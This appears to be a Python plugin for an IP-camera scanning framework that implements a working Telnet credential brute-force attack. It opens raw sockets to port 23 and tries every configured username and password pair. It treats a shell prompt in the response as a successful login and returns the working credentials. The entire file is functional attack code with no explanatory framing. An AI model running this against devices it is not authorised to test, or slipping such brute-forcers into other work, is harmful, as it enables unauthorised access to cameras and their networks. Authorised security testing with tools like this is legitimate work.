"""Telnet Credential Brute Force for IP Cameras"""
import socket
import time

from loguru import logger

from .base import POCTemplate


class TelnetBruteForce(POCTemplate):

    def __init__(self, config):
        super().__init__(config)
        self.name = self.get_file_name(__file__)
        self.product = 'ipcamera'
        self.product_version = ''
        self.ref = ""
        self.level = POCTemplate.level.low
        self.desc = """
        Telnet service brute force attack.
        Some IP cameras expose Telnet for management.
        """

    def _check_telnet(self, ip, port, user, password, timeout=5):
        """Check Telnet credentials"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(timeout)
            sock.connect((ip, port))

            # Receive banner
            banner = sock.recv(1024).decode(errors='ignore')

            # Send username
            sock.send(f"{user}\r\n".encode())
            time.sleep(0.5)

            # Receive prompt
            sock.recv(1024)

            # Send password
            sock.send(f"{password}\r\n".encode())
            time.sleep(0.5)

            # Receive response
            response = sock.recv(1024).decode(errors='ignore')

            sock.close()

            # Check for successful login
            if '$' in response or '#' in response or '>' in response:
                return True
            return False

        except Exception as e:
            logger.debug(f"Telnet error: {e}")
            return False

    def verify(self, ip, port=23):
        # Check if port is open first
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((ip, port))
            sock.close()
            if result != 0:
                return None
        except:
            return None

        for user in self.config.users:
            for password in self.config.passwords:
                if self._check_telnet(ip, port, user, password):
                    return ip, str(port), self.product, str(user), str(password), self.name

        return None

    def exploit(self, results):
        # Telnet doesn't have snapshots
        return 0


POCTemplate.register_poc(TelnetBruteForce)
